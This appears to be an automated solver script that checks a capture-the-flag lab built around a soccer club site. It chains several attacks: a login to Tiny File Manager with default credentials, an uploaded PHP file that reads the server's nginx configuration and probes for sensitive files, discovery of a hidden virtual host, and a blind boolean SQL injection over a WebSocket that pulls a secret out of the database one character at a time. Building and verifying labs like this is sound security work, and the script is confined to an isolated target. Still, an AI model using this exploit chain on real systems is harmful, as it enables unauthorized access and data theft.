#!/usr/bin/env python3
"""Black-box attacker over HTTP + WebSocket; no access to target filesystem."""
import base64
import hashlib
import http.cookiejar
import json
import os
import re
import secrets
import socket
import struct
import urllib.error
import urllib.parse
import urllib.request
import uuid

TARGET_IP = os.environ.get('TARGET_IP')
if not TARGET_IP:
    raise RuntimeError('TARGET_IP must be supplied by the isolated E2E runner')
BASE = os.environ.get('TARGET_URL', 'http://' + TARGET_IP + ':8080').rstrip('/')
SOCKET = os.environ.get('TARGET_WS', 'ws://' + TARGET_IP + ':9091')
PUBLIC_HOST = TARGET_IP + ':8080'
assert urllib.parse.urlsplit(BASE).hostname == TARGET_IP
FLAG = os.environ['EXPECTED_USER_FLAG']
if os.geteuid() == 0:
    os.setgroups([])
    os.setgid(65534)
    os.setuid(65534)
assert re.fullmatch(r'TTP\{[A-Za-z0-9_]+\}', FLAG)
jar = http.cookiejar.CookieJar()
class TargetRedirect(urllib.request.HTTPRedirectHandler):
    """Follow the original app's absolute redirects within the isolated target's port."""
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        dest = urllib.parse.urlsplit(newurl)
        origin = urllib.parse.urlsplit(BASE)
        rewritten = urllib.parse.urlunsplit((origin.scheme, origin.netloc, dest.path, dest.query, dest.fragment))
        return super().redirect_request(req, fp, code, msg, headers, rewritten)

client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar), TargetRedirect())

def get(path, host=PUBLIC_HOST):
    req = urllib.request.Request(BASE + path, headers={'Host': host})
    with client.open(req, timeout=20) as response:
        return response.status, response.read().decode('utf-8', 'replace')

def post_form(path, data, host=PUBLIC_HOST):
    req = urllib.request.Request(BASE + path, data=urllib.parse.urlencode(data).encode(), headers={
        'Content-Type': 'application/x-www-form-urlencoded', 'Host': host
    })
    with client.open(req, timeout=20) as response:
        return response.status, response.read().decode('utf-8', 'replace')

def upload_php(filename, contents):
    boundary = '----soccer' + uuid.uuid4().hex
    fields = [
        ('--' + boundary + '\r\nContent-Disposition: form-data; name="fullpath"\r\n\r\n' + filename + '\r\n').encode(),
        ('--' + boundary + '\r\nContent-Disposition: form-data; name="file"; filename="' + filename + '"\r\nContent-Type: application/octet-stream\r\n\r\n').encode() + contents.encode() + b'\r\n'
    ]
    body = b''.join(fields) + ('--' + boundary + '--\r\n').encode()
    req = urllib.request.Request(BASE + '/tiny/index.php?p=', data=body, headers={
        'Content-Type': 'multipart/form-data; boundary=' + boundary, 'Host': PUBLIC_HOST
    })
    with client.open(req, timeout=30) as response:
        return response.status, response.read().decode('utf-8', 'replace')

class WebSocketClient:
    """Minimal RFC 6455 client using Python stdlib; no external WebSocket package."""
    GUID = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"

    def __init__(self, url, timeout=15, cookie=None):
        parsed = urllib.parse.urlsplit(url)
        if parsed.scheme != "ws" or not parsed.hostname or not parsed.port:
            raise ValueError("TARGET_WS must be a ws://host:port URL")
        self.sock = socket.create_connection((parsed.hostname, parsed.port), timeout=timeout)
        self.sock.settimeout(timeout)
        self.pending = b""
        key = base64.b64encode(secrets.token_bytes(16)).decode("ascii")
        path = parsed.path or "/"
        if parsed.query:
            path += "?" + parsed.query
        request = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: {parsed.netloc}\r\n"
            "Upgrade: websocket\r\n"
            "Connection: Upgrade\r\n"
            f"Sec-WebSocket-Key: {key}\r\n"
            f"Sec-WebSocket-Version: 13\r\n" + (f"Cookie: {cookie}\r\n" if cookie else "") + "\r\n"
        )
        self.sock.sendall(request.encode("ascii"))
        response = b""
        while b"\r\n\r\n" not in response:
            chunk = self.sock.recv(4096)
            if not chunk:
                raise ConnectionError("WebSocket handshake closed unexpectedly")
            response += chunk
            if len(response) > 16384:
                raise ConnectionError("WebSocket handshake headers too large")
        header, self.pending = response.split(b"\r\n\r\n", 1)
        lines = header.decode("latin-1").split("\r\n")
        if not lines[0].startswith("HTTP/1.1 101"):
            raise ConnectionError("WebSocket upgrade rejected: " + lines[0])
        headers = {}
        for line in lines[1:]:
            if ":" in line:
                name, value = line.split(":", 1)
                headers[name.strip().lower()] = value.strip()
        expected = base64.b64encode(hashlib.sha1((key + self.GUID).encode()).digest()).decode()
        if headers.get("sec-websocket-accept") != expected:
            raise ConnectionError("Invalid WebSocket Sec-WebSocket-Accept")

    def _read_exact(self, count):
        data = bytearray()
        if self.pending:
            take = min(count, len(self.pending))
            data.extend(self.pending[:take])
            self.pending = self.pending[take:]
        while len(data) < count:
            chunk = self.sock.recv(count - len(data))
            if not chunk:
                raise ConnectionError("WebSocket closed before frame completed")
            data.extend(chunk)
        return bytes(data)

    def send(self, message):
        payload = message.encode("utf-8")
        mask = secrets.token_bytes(4)
        length = len(payload)
        if length < 126:
            header = bytes((0x81, 0x80 | length))
        elif length <= 65535:
            header = bytes((0x81, 0xFE)) + struct.pack("!H", length)
        else:
            header = bytes((0x81, 0xFF)) + struct.pack("!Q", length)
        masked = bytes(value ^ mask[index % 4] for index, value in enumerate(payload))
        self.sock.sendall(header + mask + masked)

    def recv(self):
        while True:
            first, second = self._read_exact(2)
            opcode = first & 0x0F
            length = second & 0x7F
            if length == 126:
                length = struct.unpack("!H", self._read_exact(2))[0]
            elif length == 127:
                length = struct.unpack("!Q", self._read_exact(8))[0]
            mask = self._read_exact(4) if second & 0x80 else b""
            payload = self._read_exact(length)
            if mask:
                payload = bytes(value ^ mask[index % 4] for index, value in enumerate(payload))
            if opcode == 0x8:
                raise ConnectionError("WebSocket server closed the connection")
            if opcode == 0x9:
                self._send_control(0xA, payload)
                continue
            if opcode in (0x1, 0x2):
                return payload.decode("utf-8")

    def _send_control(self, opcode, payload):
        mask = secrets.token_bytes(4)
        header = bytes((0x80 | opcode, 0x80 | len(payload)))
        masked = bytes(value ^ mask[index % 4] for index, value in enumerate(payload))
        self.sock.sendall(header + mask + masked)

    def close(self):
        try:
            self._send_control(0x8, b"")
        finally:
            self.sock.close()


def check(ws, ticket):
    ws.send(json.dumps({'id': ticket}))
    answer = ws.recv()
    assert answer in ('Ticket Exists', "Ticket Doesn't Exist"), (ticket, answer)
    return answer == 'Ticket Exists'

def predicate(ws, sql):
    return check(ws, '0 OR (' + sql + ')')

def extract_number(ws, expression, maximum=120):
    lo, hi = 0, maximum
    while lo < hi:
        mid = (lo + hi) // 2
        if predicate(ws, '(' + expression + ') > ' + str(mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo

print('[1/10] Public soccer page via the literal target IP and natural /tiny/ discovery')
_, home = get('/')
assert 'CITY LEAGUE' in home and 'Tiny File Manager' not in home
_, fm = get('/tiny/')
assert 'Tiny File Manager' in fm and 'fm_usr' in fm

try:
    get('/player/check.html')
    raise AssertionError('Public soccer host leaked supporter-only ticket UI')
except urllib.error.HTTPError as err:
    assert err.code == 404, err.code

print('[2/10] Original Tiny File Manager vendor account')
_, fm = post_form('/tiny/index.php', {'fm_usr': 'admin', 'fm_pwd': 'admin@123'})
assert 'Logout' in fm or 'logout' in fm.lower() or 'uploads' in fm, fm[:700]
assert any(cookie.name == 'filemanager' for cookie in jar)

print('[3/10] Native Tiny File Manager multipart upload')
name = 'review_' + uuid.uuid4().hex[:8] + '.php'
php = "<?php header('Content-Type: text/plain'); echo file_get_contents('/etc/nginx/conf.d/soccer.conf'); echo '\\nFLAG_FILE='.(is_file('/home/player/user.txt')?'PRESENT':'ABSENT'); echo '\\nDB_SEED='.(is_readable('/opt/soccer/init.sql')?'READABLE':'UNREADABLE'); echo '\\nNODE_SOURCE='.(is_readable('/opt/soccer/server.js')?'READABLE':'UNREADABLE'); ?>"
status, response = upload_php(name, php)
assert status == 200 and 'success' in response.lower(), response[:500]

print('[4/10] PHP foothold reads real nginx vhost config, not the goal')
_, leaked = get('/tiny/uploads/' + name)
assert 'soc-player.soccer.trytopwn.test' in leaked and '127.0.0.1:3000' in leaked, leaked
assert 'FLAG_FILE=ABSENT' in leaked and 'DB_SEED=UNREADABLE' in leaked and 'NODE_SOURCE=UNREADABLE' in leaked

print('[5/10] Secondary vhost mirrors the club site and exposes Match')
_, second = get('/', host='soc-player.soccer.trytopwn.test')
assert 'Every match starts here.' in second and 'href="/matches"' in second
assert 'href="/register"' in second and 'href="/login"' in second
_, matches_page = get('/matches', host='soc-player.soccer.trytopwn.test')
assert 'Matches' in matches_page and '/api/matches' in matches_page
_, matches_json = get('/api/matches', host='soc-player.soccer.trytopwn.test')
matches = json.loads(matches_json)
assert len(matches) >= 2
assert any(match['status'] == 'completed' for match in matches)
assert all(match['status'] == 'completed' for match in matches) and all(match['home_score'] is not None for match in matches)
_, registration_page = get('/register', host='soc-player.soccer.trytopwn.test')
assert 'Create your account' in registration_page
_, login_screen = get('/check', host='soc-player.soccer.trytopwn.test')
assert 'Supporter sign in' in login_screen and 'Check your ticket' not in login_screen

print('[6/10] MariaDB-backed registration issues a unique complimentary ticket')
fan = 'fan_' + uuid.uuid4().hex[:8]
fan_password = 'strong-local-password'
_, registered = post_form('/register', {'username':fan,'password':fan_password}, host='soc-player.soccer.trytopwn.test')
assert 'Check your ticket.' in registered and 'Your complimentary match ticket' in registered
_, profile = get('/api/me', host='soc-player.soccer.trytopwn.test')
profile_data = json.loads(profile)
assert profile_data['username'] == fan
ticket_id = int(profile_data['ticket_id'])
assert 100000 <= ticket_id <= 999999
try:
    post_form('/register', {'username':fan,'password':fan_password}, host='soc-player.soccer.trytopwn.test')
    raise AssertionError('Duplicate supporter registration was accepted')
except urllib.error.HTTPError as err:
    assert err.code == 409
try:
    post_form('/login', {'username':fan,'password':'incorrect-password'}, host='soc-player.soccer.trytopwn.test')
    raise AssertionError('Incorrect supporter password was accepted')
except urllib.error.HTTPError as err:
    assert err.code == 401
fan_two = 'fan_' + uuid.uuid4().hex[:8]
_, registered_two = post_form('/register', {'username':fan_two,'password':fan_password}, host='soc-player.soccer.trytopwn.test')
assert 'Check your ticket.' in registered_two
_, profile_two = get('/api/me', host='soc-player.soccer.trytopwn.test')
ticket_id_two = int(json.loads(profile_two)['ticket_id'])
assert 100000 <= ticket_id_two <= 999999 and ticket_id_two != ticket_id
post_form('/logout', {}, host='soc-player.soccer.trytopwn.test')
_, logged_back = post_form('/login', {'username':fan,'password':fan_password}, host='soc-player.soccer.trytopwn.test')
assert 'Check your ticket.' in logged_back
_, profile_after_registration = get('/api/me', host='soc-player.soccer.trytopwn.test')
assert int(json.loads(profile_after_registration)['ticket_id']) == ticket_id
cookies = '; '.join(c.name + '=' + c.value for c in jar if c.name == 'soccer.sid')
assert 'soccer.sid=' in cookies, 'No signed supporter session cookie'
print('PASS: separate supporter accounts receive unique tickets and keep them across sign-in')

print('[7/10] Session-gated real WebSocket / MariaDB boolean oracle')
try:
    probe = WebSocketClient(SOCKET, timeout=15)
    probe.close()
    raise AssertionError('WebSocket allowed anonymous ticket checks')
except ConnectionError as err:
    assert '401' in str(err), str(err)
ws = WebSocketClient(SOCKET, timeout=15, cookie=cookies)
assert check(ws, str(ticket_id))
assert not check(ws, '999999999')
assert check(ws, '0 OR 1=1')
assert not check(ws, '0 OR 1=2')

print('[8/10] Blindly extract database username')
account = "(SELECT username FROM accounts WHERE id=1)"
name_length = extract_number(ws, 'LENGTH(' + account + ')', 20)
assert name_length == len('player')
user = ''.join(chr(extract_number(ws, 'ASCII(SUBSTRING(' + account + ',' + str(i) + ',1))', 126)) for i in range(1, name_length + 1))
assert user == 'player', user

print('[9/10] Extract actual per-instance flag over WebSocket only')
expr = "(SELECT goal FROM accounts WHERE username='player')"
length = extract_number(ws, 'LENGTH(' + expr + ')', 100)
assert length == len(FLAG), (length, len(FLAG))
found = ''.join(chr(extract_number(ws, 'ASCII(SUBSTRING(' + expr + ',' + str(i) + ',1))', 126)) for i in range(1, length + 1))
assert found == FLAG, (found, FLAG)
ws.close()

print('[10/10] Flag is not in public HTTP routes; logout and re-login preserve ticket')
try:
    get('/user.txt')
    raise AssertionError('Flag is publicly reachable')
except urllib.error.HTTPError as err:
    assert err.code == 404
_, signed_out = post_form('/logout', {}, host='soc-player.soccer.trytopwn.test')
assert 'Supporter sign in' in signed_out
_, after_logout = get('/check', host='soc-player.soccer.trytopwn.test')
assert 'Supporter sign in' in after_logout and 'Check your ticket' not in after_logout
try:
    get('/api/me', host='soc-player.soccer.trytopwn.test')
    raise AssertionError('Unauthenticated API returned supporter details')
except urllib.error.HTTPError as err:
    assert err.code == 401
_, logged_in = post_form('/login', {'username':fan,'password':fan_password}, host='soc-player.soccer.trytopwn.test')
assert 'Check your ticket.' in logged_in, 'Persisted supporter login failed'
_, profile_after_login = get('/api/me', host='soc-player.soccer.trytopwn.test')
assert int(json.loads(profile_after_login)['ticket_id']) == ticket_id
print('PASS: real supporter logout, login and assigned ticket persistence')
print('PASS: upstream file manager -> PHP foothold -> vhost -> MariaDB WebSocket SQLi -> ' + found)
